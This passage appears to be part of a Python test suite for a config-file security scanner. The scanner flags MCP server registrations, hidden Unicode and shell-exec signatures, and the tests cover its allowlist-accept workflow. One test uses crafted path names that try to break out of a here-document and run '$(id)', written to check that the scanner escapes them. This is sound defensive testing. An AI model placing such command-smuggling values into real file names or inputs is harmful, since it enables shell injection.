        self.assertEqual((rep.verdict, rep.accepted_count()), ("BLOCK", 0))

    def test_hidden_text_and_unicode_in_a_prose_file_are_never_offered_or_accepted(self):
        path = self.prose("# Build\n\nRun `npx prettier`.\u200b\n")
        rep = guard.scan_file(path, {}, True)
        entries, _ = guard.accept_entries(rep)
        self.assertEqual([e["rule"] for e in entries], ["SIG-EXEC"])
        allow, _ = self.load(entries)
        rep = guard.scan_file(path, allow, True)
        self.assertEqual((rep.verdict, sorted((f.rule, f.severity) for f in rep.findings)),
                         ("WARN", [("SIG-EXEC", "info"), ("UNI-ZW", "warn")]))

    def test_accept_line_resolves_the_path_once_for_thousands_of_findings(self):
        # Windows realpath costs about a millisecond; one call per finding put a 5,000-server config over
        # the 2 s budget in CI. The line shows 20 entries and counts the rest.
        findings = [guard.Finding("CFG-MCP", "warn", i + 1, 0, "(top)", f"MCP server registered: s{i}", "")
                    for i in range(5000)]
        for i, f in enumerate(findings):
            f.bound = [["mcpServers", f"s{i}"], {"command": "x"}]
        rep = guard.FileReport(self.settings, "config", findings, [], {}, 0.0, "a" * 64)
        with mock.patch("os.path.realpath", wraps=os.path.realpath) as real:
            lines = guard.closing_lines(rep, False)
        self.assertLessEqual(real.call_count, 1)
        accept = next(ln for ln in lines if ln.startswith("accept:"))
        self.assertIn("the 5000 flagged entries are yours", accept)

    def test_accept_merges_into_what_the_allowlist_holds_and_says_how_many(self):
        two = b'{"mcpServers": {"srv": {"command": "/x/srv"}, "other": {"command": "/x/other"}}}\n'
        self.write(self.settings, two)
        first = guard.accept_entries(guard.scan_file(self.settings, {}))[0][:1]
        mine = {"path": "/elsewhere/x.json", "sha256": "b" * 64, "rule": "CFG-HOOK", "line": 3}
        self.load([mine] + first)
        code, out, payload = self.run_accept(self.settings)
        self.assertEqual(code, 0)
        self.assertIn("with the 2 entries it holds and 1 new entry:", out)
        merged = json.loads(payload)
        self.assertEqual(merged[:2], [mine] + first)  # what was there stays, in its order
        self.assertEqual([e["about"] for e in merged[2:]], ["MCP server registered: other: /x/other"])
        self.load(merged)  # the user ran the command: both servers are accepted, nothing more is offered
        code, out, payload = self.run_accept(self.settings)
        self.assertEqual((code, payload), (0, None))
        self.assertTrue(out.rstrip().endswith(": CLEAN, nothing to accept"), out)

    def test_accept_offers_nothing_for_a_block_and_merges_nothing_into_an_unreadable_allowlist(self):
        block = os.path.join(self.home, "proj", ".mcp.json")
        self.write(block, b'{"mcpServers": {"s": {"command": "bash"}}}\n')
        code, out, payload = self.run_accept(block)
        self.assertEqual((code, payload), (0, None))
        self.assertIn("BLOCK, which cannot be accepted yet; nothing is offered", out)
        self.write(self.allow_path, b"not json")
        code, out, payload = self.run_accept(self.settings)
        self.assertEqual(code, 1)
        self.assertIn("cannot be read (not valid JSON), so nothing is merged", out)
        self.assertNotIn(guard.HEREDOC_END, out)

    def test_nothing_from_a_scanned_file_can_end_the_here_document_or_reach_the_shell(self):
        """The only things printed outside the JSON line are the allowlist's own folder and path, shell-quoted.
        A scanned path holding a line break, a quote, a dollar sign or the end marker stays inside one escaped,
        ASCII JSON line."""
        names = ["evil\n" + guard.HEREDOC_END + "\n$(id)", "it's \"q\" `x`", "\u0141\u4e2d " + guard.HEREDOC_END]
        if os.name == "nt":
            names = ["it's \u0141\u4e2d " + guard.HEREDOC_END]
        for name in names:
            with self.subTest(name=name):
                path = os.path.join(self.home, "proj", name, "settings.json")
                self.write(path, SETTINGS)
                code, out, payload = self.run_accept(path)
                self.assertEqual(code, 0)
                self.assertTrue(payload.isascii(), payload)
                self.assertEqual([e["path"] for e in json.loads(payload)], [os.path.realpath(path)])
                lines = out.splitlines()  # the end marker is a whole line once, as the last line, and nowhere else
                self.assertEqual(lines.count(guard.HEREDOC_END), 0 if os.name == "nt" else 1)
                command = next((ln for ln in lines if ln.startswith("mkdir -p ")), "")
                self.assertNotIn(name.split("\n")[0], command)  # the scanned path never reaches the command

    def test_hook_line_and_verdict_line_count_accepted(self):
        two = b'{"mcpServers": {"srv": {"command": "/x/srv"},\n "other": {"command": "/x/other"}}}\n'
        self.write(self.settings, two)
        allow, _ = self.load([self.entry(two)])  # line 1 accepted, line 2 not
        rep = guard.scan_file(self.settings, allow)
        self.assertEqual(rep.verdict, "WARN")
        self.assertIn("1 warn, 1 info, 1 accepted", guard.closing_lines(rep, False)[0])
        msg, ctx = guard.hook_messages([rep], "py", "g.py")
        self.assertIn(": CFG-MCP x1 (1 accepted) | L2 ", msg)
        self.assertIn("(CFG-MCP x1 (1 accepted))", ctx)


if __name__ == "__main__":
    unittest.main()
